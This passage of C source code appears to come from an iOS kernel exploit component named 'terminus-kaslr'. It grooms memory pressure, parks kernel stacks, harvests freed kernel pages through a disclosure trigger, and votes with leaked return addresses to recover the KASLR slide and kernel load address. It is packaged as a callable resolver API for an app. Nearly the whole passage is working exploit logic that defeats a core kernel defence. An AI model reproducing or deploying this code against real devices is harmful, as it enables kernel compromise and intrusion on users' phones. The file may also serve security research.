	       "comp grow/shrink/emerg %llu/%llu/%llu MB (base %llu MB), "
	       "uncomp grow/shrink/emerg %llu/%llu/%llu MB (base %llu MB)\n",
	       (unsigned long long)(memsize >> 20),
	       (size_t)(proc_avail >> 20),
	       sq ? sq_cap * (int)(SQ_CHUNK >> 20) : 0, (unsigned)SQ_MAX_HOLD_PCT,
	       (unsigned)SQ_FREE_GOAL_PAGES, (unsigned)SQ_FREE_FLOOR_PAGES,
	       sq_pages_mb(sq_avail_floor_pages),
	       sq_pages_mb(sq_comp_grow_pages),
	       sq_pages_mb(sq_comp_shrink_pages),
	       sq_pages_mb(sq_comp_emergency_pages),
	       sq_pages_mb(sq_base_comp_pages),
	       sq_pages_mb(sq_uncomp_grow_pages),
	       sq_pages_mb(sq_uncomp_shrink_pages),
	       sq_pages_mb(sq_uncomp_emergency_pages),
	       sq_pages_mb(sq_base_uncomp_pages));
}

/* Returns the MB held. */
static size_t squeeze(void)
{
	double t = now();
	if (sq) {
		for (int i = 0; i < sq_n; i++)
			if (sq[i])
				munmap(sq[i], SQ_CHUNK);
		free(sq);
	}
	sq = NULL;
	sq_n = 0;
	sq_cap = 0;
	sq_alloc_cap = 0;
	sq_vm_valid = 0;
	sq_vm_warned = 0;
	sq_sample_gen = 0;
	sq_budget_gen = 0;
	sq_grow_budget = 0;
	sq_drop_gen = 0;
	sq_last_sample = 0;
	sq_last_note_time = t - 10.0;
	sq_last_note_code = -1;
	sq_sustain_on = 0;
	sq_configure();
	if (!sq || sq_cap <= 0) {
		printf("    squeeze state: no hold budget (stats=%d cap=%d chunks)\n",
		       sq_vm_valid, sq_cap);
		return 0;
	}

	const char *stop = "cap";
	while (sq_n < sq_cap) {
		t = now();
		uint64_t proc_avail = os_proc_available_memory();
		int sampled = sq_vm_sample(t);
		const SqVMStats *v = sampled ? &sq_vm : NULL;
		const char *block = sq_grow_blocker(v, proc_avail);
		if (block) {
			if (!strcmp(block, "sample-budget")) {
				usleep(20 * 1000);
				continue;
			}
			stop = block;
			break;
		}
		if (!sq_append_chunk()) {
			stop = "mmap";
			break;
		}
		if (sq_grow_budget > 0)
			sq_grow_budget--;
		if (sq_n % SQ_LOG_CHUNKS == 0)
			sq_note(1, NULL, t, os_proc_available_memory(), 1);
		usleep(SQ_FILL_INTERVAL_US);
	}
	if (sq_n >= sq_cap)
		stop = "cap";
	uint64_t proc_avail = os_proc_available_memory();
	if (!sq_vm_valid) {
		if (sq_n > 0)
			sq_drop_oldest(sq_n);
		sq_note(1, "vm-stats-release", now(), proc_avail, 1);
		return 0;
	}
	sq_note(1, stop, now(), proc_avail, 1);
	if (sq_vm_valid)
		sq_sustain_on = !sq_comp_emergency_elevated(&sq_vm) &&
		                !(sq_avail_floor_pages &&
		                  sq_available_pages(&sq_vm) <
		                      sq_avail_floor_pages * 3 / 4) &&
		                sq_vm.free_pages >= SQ_FREE_FLOOR_PAGES / 2 &&
		                proc_avail >= SQ_APP_MARGIN / 2;
	sustain_stop = 0;
	sustain_live = !pthread_create(&sustain_tid, NULL, sustain_thread, NULL);
	return (size_t)sq_n * (SQ_CHUNK >> 20);
}

/* The controller: called every groom tick. Too little pressure and the pageout
 * scan stops, and with it the collection at the next tick; too much and jetsam
 * takes the app. Stats-driven drops happen at most once per fresh sample so a
 * cached sample cannot drain the hold; growth is limited by the sample chunk
 * budget and rotation replenishes pressure at the hold cap. */
static void squeeze_hold(void)
{
	if (!sq)
		return;
	double t = now();
	uint64_t proc_avail = os_proc_available_memory();
	int sampled = sq_vm_sample(t);
	const SqVMStats *v = sampled ? &sq_vm : NULL;
	if (proc_avail < SQ_APP_MARGIN / 2 && sq_n > 0) {
		if (sq_drop_oldest(1))
			sq_note(2, "process-headroom", t, proc_avail, 0);
	}
	if (!v) {
		sq_sustain_on = 0;
		if (sq_n > 0 &&
		    sq_drop_oldest(sq_n) > 0)
			sq_note(3, "vm-stats", t, proc_avail, 0);
		return;
	}
	sq_sustain_on = !sq_comp_emergency_elevated(v) &&
	                !(sq_avail_floor_pages &&
	                  sq_available_pages(v) <
	                      sq_avail_floor_pages * 3 / 4) &&
	                v->free_pages >= SQ_FREE_FLOOR_PAGES / 2 &&
	                proc_avail >= SQ_APP_MARGIN / 2;
	if (sq_sample_gen != sq_drop_gen) {
		sq_drop_gen = sq_sample_gen;
		const char *emergency = sq_backoff_reason(v, proc_avail, 1);
		if (emergency) {
			if (sq_drop_oldest(SQ_DROP_EMERGENCY)) {
				sq_sustain_on = 0;
				sq_note(3, emergency, t, proc_avail, 0);
			}
			return;
		}
		const char *shrink = sq_backoff_reason(v, proc_avail, 0);
		if (shrink) {
			if (sq_drop_oldest(SQ_DROP_SHRINK))
				sq_note(2, shrink, t, proc_avail, 0);
			return;
		}
		if (v->free_pages < SQ_FREE_FLOOR_PAGES && sq_n > 0) {
			if (sq_drop_oldest(1))
				sq_note(2, "free-floor", t, proc_avail, 0);
		}
	}
	if (sq_n > sq_cap &&
	    (sq_n >= sq_alloc_cap || v->free_pages <= SQ_FREE_GOAL_PAGES)) {
		if (sq_drop_oldest(sq_n - sq_cap))
			sq_note(2, "rotate-trim", t, proc_avail, 0);
	}
	const char *block = sq_grow_blocker(v, proc_avail);
	if (block) {
		if (strcmp(block, "sample-budget") != 0 &&
		    strcmp(block, "free-goal") != 0)
			sq_note(0, block, t, proc_avail, 0);
		return;
	}
	if (sq_append_chunk()) {
		if (sq_grow_budget > 0)
			sq_grow_budget--;
		sq_note(1, sq_n > sq_cap ? "rotate" : "free-high", t, proc_avail, 0);
	}
}

/* Joined, not detached: a release landing mid-walk would unmap memory the
 * sustain thread is reading. */
static void squeeze_release(void)
{
	sustain_stop = 1;
	sq_sustain_on = 0;
	if (sustain_live)
		pthread_join(sustain_tid, NULL);
	sustain_live = 0;
	if (sq) {
		for (int i = 0; i < sq_n; i++)
			if (sq[i])
				munmap(sq[i], SQ_CHUNK);
		free(sq);
	}
	sq = NULL;
	sq_n = 0;
	sq_cap = 0;
	sq_alloc_cap = 0;
	sq_mem_pages = 0;
	sq_avail_floor_pages = 0;
	sq_base_comp_pages = 0;
	sq_base_uncomp_pages = 0;
	sq_comp_grow_pages = 0;
	sq_comp_shrink_pages = 0;
	sq_comp_emergency_pages = 0;
	sq_uncomp_grow_pages = 0;
	sq_uncomp_shrink_pages = 0;
	sq_uncomp_emergency_pages = 0;
	sq_vm_valid = 0;
	sq_vm_warned = 0;
	sq_sample_gen = 0;
	sq_budget_gen = 0;
	sq_grow_budget = 0;
	sq_drop_gen = 0;
	sq_last_sample = 0;
	sq_last_note_time = 0;
	sq_last_note_code = -1;
	if (sq_host) {
		mach_port_deallocate(mach_task_self(), sq_host);
		sq_host = MACH_PORT_NULL;
	}
}

/* ----------------------------------------------------- recognize, vote */

#define SEEN_BITS 22
#define SEEN_SZ   (1u << SEEN_BITS)
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;
static uint32_t *votes, *seen;
static size_t nseen;
static uint64_t g_runs, g_pages, g_chainpages;
static int g_ticks, g_parks;

/* Votes are additive over distinct words, so each disclosed low-32 word is
 * counted once however often it comes back. */
static void vote(uint64_t w)
{
	uint32_t lo = (uint32_t)w;
	if (!lo)
		return;
	uint32_t i = (lo * 2654435761u) >> (32 - SEEN_BITS);
	for (;;) {
		if (!seen[i]) {
			if (nseen * 4 > SEEN_SZ * 3)
				return;
			seen[i] = lo;
			nseen++;
			break;
		}
		if (seen[i] == lo)
			return;
		i = (i + 1) & (SEEN_SZ - 1);
	}
	uint32_t b = lo & (SLIDE_ALIGN - 1);
	for (uint32_t j = ra_off[b]; j < ra_off[b + 1]; j++)
		votes[((lo - ra_flat[j]) / SLIDE_ALIGN) & (NSLIDES - 1)]++;
}

static void vote_top(uint32_t *best, uint32_t *v1, uint32_t *v2)
{
	uint32_t b = 0, a = 0, c = 0;
	for (uint32_t s = 1; s < NSLIDES; s++) {
		uint32_t v = votes[s];
		if (v > a) {
			c = a;
			a = v;
			b = s;
		} else if (v > c) {
			c = v;
		}
	}
	*best = b;
	*v1 = a;
	*v2 = c;
}

/* Find the longest frame-record chain in one kernel page and vote with each
 * saved return address on it. Saved x29 is not signed, which makes the chain
 * findable; the saved x30 beside it usually is, which is why the vote uses
 * the low 32 bits. Three links minimum. */
static void scan_page(const unsigned char *pg)
{
	const uint64_t *w = (const uint64_t *)(const void *)pg;
	int best_len = 0, best_off = -1;
	for (unsigned o = 0; o + 16 < KPAGE; o += 16) {
		uint64_t v = w[o / 8];
		if ((v & KVA_MASK) != KVA_BAND)
			continue;
		uint64_t base = v & ~(uint64_t)(KPAGE - 1);
		unsigned oo = o;
		int len = 0;
		while ((v & KVA_MASK) == KVA_BAND && (v & ~(uint64_t)(KPAGE - 1)) == base) {
			unsigned tgt = (unsigned)(v & (KPAGE - 1));
			if (tgt <= oo || (tgt & 15) || tgt + 8 >= KPAGE)
				break;
			len++;
			oo = tgt;
			v = w[tgt / 8];
		}
		if (len > best_len) {
			best_len = len;
			best_off = (int)o;
		}
	}
	if (best_len < 3)
		return;

	g_chainpages++;
	uint64_t v = w[best_off / 8];
	uint64_t base = v & ~(uint64_t)(KPAGE - 1);
	unsigned oo = (unsigned)best_off;
	for (;;) {
		if (oo + 8 < KPAGE)
			vote(w[(oo + 8) / 8]);
		if ((v & KVA_MASK) != KVA_BAND || (v & ~(uint64_t)(KPAGE - 1)) != base)
			break;
		unsigned tgt = (unsigned)(v & (KPAGE - 1));
		if (tgt <= oo || (tgt & 15) || tgt + 8 >= KPAGE)
			break;
		oo = tgt;
		v = w[tgt / 8];
	}
}

/* ------------------------------------------------------------- harvest */

/* Cut each trigger's buffer back into the kernel pages it came from, using
 * leak_kpage_off, and scan the ones holding bytes the target never held. */
static void *harvest(void *v)
{
	(void)v;
	unsigned char *buf = malloc(leak_cap);
	static unsigned char pg[KPAGE];
	if (!buf) {
		g_stop = 2;
		return NULL;
	}
	long missed = 0;
	while (!g_stop) {
		memset(buf, 0, leak_cap);
		ssize_t got = leak_once(buf);
		if (got == -2 || (got < 0 && ++missed > 100000)) {
			g_stop = 2;
			break;
		}
		if (got < 0)
			continue;
		missed = 0;
		size_t n = (size_t)got, k = leak_kpage_off % KPAGE;
		pthread_mutex_lock(&g_lock);
		g_runs++;
		for (size_t s = 0; s < n + k; s += KPAGE) {
			size_t lo = s > k ? s - k : 0, hi = s + KPAGE - k;
			if (hi > n)
				hi = n;
			int foreign = 0;
			for (size_t i = lo; i < hi && !foreign; i++)
				foreign = !leak_expected(buf, i);
			if (!foreign)
				continue;
			memset(pg, 0, KPAGE);
			memcpy(pg + (lo + k - s), buf + lo, hi - lo);
			g_pages++;
			scan_page(pg);
		}
		pthread_mutex_unlock(&g_lock);
	}
	free(buf);
	return NULL;
}

/* ---------------------------------------------------------------- main */

static int kslide_main(int argc, char **argv)
{
	double budget = 600;
	int a = 1;
	if (a + 1 < argc && !strcmp(argv[a], "-t")) {
		budget = atof(argv[a + 1]);
		a += 2;
	}
	if (a >= argc) {
		fprintf(stderr, "usage: %s [-t seconds] %s\n", argv[0], leak_usage);
		return 2;
	}
	unsigned kss = sysctl_u32("kern.stack_size");   /* 0: not readable here */
	if (sysctl_u32("hw.pagesize") != KPAGE || (kss && kss != KPAGE)) {
		fprintf(stderr, "this needs %u-byte pages and kernel stacks; this machine "
			"has %u and %u\n", KPAGE, sysctl_u32("hw.pagesize"),
			sysctl_u32("kern.stack_size"));
		return 2;
	}

	char ver[32] = "?", build[32] = "?";
	size_t l = sizeof ver;
	sysctlbyname("kern.osproductversion", ver, &l, NULL, 0);
	l = sizeof build;
	sysctlbyname("kern.osversion", build, &l, NULL, 0);
	setvbuf(stdout, NULL, _IOLBF, 0);
	printf("[*] iOS %s (%s), uid %d\n", ver, build, (int)getuid());

	kslide_kc_unusable = 0;
	if (kc_load() || ra_build()) {
		kslide_kc_unusable = 1;
		return 2;
	}
	KVA_BAND = kern_base & KVA_MASK;
	/* main can run more than once in a process (the app's Run button) */
	free(votes);
	free(seen);
	nseen = 0;
	g_stop = 0;
	g_runs = g_pages = g_chainpages = 0;
	g_ticks = g_parks = 0;
	votes = calloc(NSLIDES, sizeof *votes);
	seen = calloc(SEEN_SZ, sizeof *seen);
	if (!votes || !seen)
		return 2;
	printf("[*] kernelcache %s\n    com.apple.kernel %s (kern.uuid), %zu candidate "
	       "return addresses\n", kc_path, kc_uuid, ra_n);

	int rc = leak_setup(argc - a, argv + a);
	if (rc) {
		g_trigger_unavailable = 1;
		return rc;
	}

	double t0 = now();
	pthread_t h;
	if (pthread_create(&h, NULL, harvest, NULL)) {
		perror("pthread_create");
		leak_teardown();
		return 2;
	}
	/* Park before the squeeze: if nothing has run stack_collect() since the
	 * last 5 s stack tick, the pressure the squeeze creates runs it at once.
	 * Otherwise it runs at the next tick. */
	double lavg[3] = { 0 }, plavg[3] = { 0 }, repulse = 0, last_tick = now();
	uint64_t chains_at_tick = 0;
	int have_lavg = getloadavg(plavg, 3) == 3;
	printf("[*] tick source: %s\n", have_lavg ? "getloadavg" : "5 s timer (getloadavg refused)");
	g_parks = 1;
	if (park_grow(PARK))
		fprintf(stderr, "could not start the park threads\n");
	int park_n = PARK;
	double held_s = kstack_park(park_n);
	{
		uint64_t mem = 0;
		size_t ml = sizeof mem;
		sysctlbyname("hw.memsize", &mem, &ml, NULL, 0);
		printf("[*] memory: %llu MB RAM, %zu MB available to this app before jetsam\n",
		       (unsigned long long)(mem >> 20), os_proc_available_memory() >> 20);
	}
	size_t held = squeeze();
	printf("[*] groom: %.2fs: %d stacks parked for %.0f ms, %zu MB held\n",
	       now() - t0, park_n, held_s * 1000, held);

	double last = t0, elapsed = 0;
	uint32_t best = 0, v1 = 0, v2 = 0;
	int fired = 0;
	while (!fired && g_stop != 2 && elapsed < budget) {
		/* The load average and the stack tick are recomputed together
		 * every 5 s, so a change in it marks a tick. With no load
		 * average, assume a tick every 5 s after the last one. */
		int tick;
		if (have_lavg) {
			getloadavg(lavg, 3);
			tick = memcmp(lavg, plavg, sizeof lavg) != 0;
		} else {
			tick = now() - last_tick >= 5.0;
		}
		if (tick) {
			memcpy(plavg, lavg, sizeof lavg);
			last_tick = now();
			g_ticks++;
			repulse = now() + 1.5;
			chains_at_tick = g_chainpages;
		}
		/* Re-park only when a tick came and went without stacks, and 1.5 s
		 * after it: then the collection has run, and the park's
		 * allocations and frees land well inside one period. */
		if (repulse && now() >= repulse) {
			repulse = 0;
			/* Someone else's churn can hold the collection target above
			 * one park; a bigger park still clears it. */
			if (g_chainpages == chains_at_tick) {
				park_n = park_n * 2 > PARK_POOL ? PARK_POOL : park_n * 2;
				park_grow(park_n);
				kstack_park(park_n);
				g_parks++;
			}
		}
		squeeze_hold();
		usleep(50 * 1000);
		pthread_mutex_lock(&g_lock);
		vote_top(&best, &v1, &v2);
		uint64_t runs = g_runs, pages = g_pages, cp = g_chainpages;
		pthread_mutex_unlock(&g_lock);
		elapsed = now() - t0;
		fired = v1 >= MIN_VOTES && v1 >= 2 * v2;
		if (fired || now() - last >= 2) {
			printf("    %6.1fs  %llu %ss  %llu pages  %llu with a frame chain  "
			       "best 0x%llx, %u votes to %u  (%d ticks, %d parks)\n", elapsed,
			       (unsigned long long)runs, leak_unit, (unsigned long long)pages,
			       (unsigned long long)cp, (unsigned long long)best * SLIDE_ALIGN,
			       v1, v2, g_ticks, g_parks);
			last = now();
		}
	}
	int failed = g_stop == 2;
	g_stop = 1;
	pthread_join(h, NULL);
	leak_teardown();
	squeeze_release();
	if (failed) {
		g_trigger_unavailable = 1;
		fprintf(stderr, "the trigger stopped working; see above\n");
		return 2;
	}
	if (!fired) {
		printf("\n[-] no slide after %.0f s: %llu pages, %llu with a frame chain, "
		       "best %u votes to %u\n", elapsed, (unsigned long long)g_pages,
		       (unsigned long long)g_chainpages, v1, v2);
		return 1;
	}
	uint64_t slide = (uint64_t)best * SLIDE_ALIGN;
	g_result.slide = slide;
	g_result.staticKernelBase = kern_base;
	g_result.runtimeKernelBase = kern_base + slide;
	printf("\n[+] KASLR slide          0x%llx\n", (unsigned long long)slide);
	printf("    kernel load address  0x%llx (com.apple.kernel)\n",
	       (unsigned long long)(kern_base + slide));
	return 0;
}

static void resolver_release(void)
{
	squeeze_release();
	park_release();
	leak_teardown();
	kc_release();
	free(ra_flat);
	ra_flat = NULL;
	free(ra_off);
	ra_off = NULL;
	ra_n = 0;
	free(votes);
	votes = NULL;
	free(seen);
	seen = NULL;
	nseen = 0;
}

KSLideStatus kslide_resolve(const char *kernelcachePath,
                            const char *writableDirectory,
                            unsigned timeoutSeconds,
                            KSLideLogCallback callback,
                            void *callbackContext,
                            KSLideResult *result)
{
	memset(&g_result, 0, sizeof g_result);
	g_trigger_unavailable = 0;
	kslide_kc_unusable = 0;
	g_log_callback = callback;
	g_log_context = callbackContext;
	snprintf(g_reason, sizeof g_reason, "%s", "resolver did not complete");

	if (!kernelcachePath || !*kernelcachePath ||
	    !writableDirectory || !*writableDirectory || !result) {
		snprintf(g_reason, sizeof g_reason, "%s", "invalid resolver arguments");
		g_log_callback = NULL;
		g_log_context = NULL;
		return KSLideStatusError;
	}
	if (timeoutSeconds == 0)
		timeoutSeconds = 60;
	if (timeoutSeconds > 600)
		timeoutSeconds = 600;
	if (setenv("KSLIDE_KC", kernelcachePath, 1) != 0) {
		snprintf(g_reason, sizeof g_reason, "cannot select kernelcache: %s",
		         strerror(errno));
		g_log_callback = NULL;
		g_log_context = NULL;
		return KSLideStatusError;
	}

	char seconds[16];
	snprintf(seconds, sizeof seconds, "%u", timeoutSeconds);
	char *argv[] = { "terminus-kaslr", "-t", seconds,
	                 (char *)writableDirectory, NULL };
	int rc = kslide_main(4, argv);
	KSLideStatus status;
	if (rc == 0) {
		*result = g_result;
		snprintf(g_reason, sizeof g_reason, "%s", "slide recovered");
		status = KSLideStatusPass;
	} else if (kslide_kc_unusable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "kernelcache is missing, malformed, or not the running build");
		status = KSLideStatusKernelcacheUnavailable;
	} else if (g_trigger_unavailable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "freed-page disclosure stopped returning pages");
		status = KSLideStatusTriggerUnavailable;
	} else if (rc == 1) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "no unambiguous slide within the time budget");
		status = KSLideStatusNotFound;
	} else {
		snprintf(g_reason, sizeof g_reason, "%s", "resolver setup failed");
		status = KSLideStatusError;
	}
	resolver_release();
	g_log_callback = NULL;
	g_log_context = NULL;
	return status;
}

const char *kslide_last_reason(void)
{
	return g_reason;
}

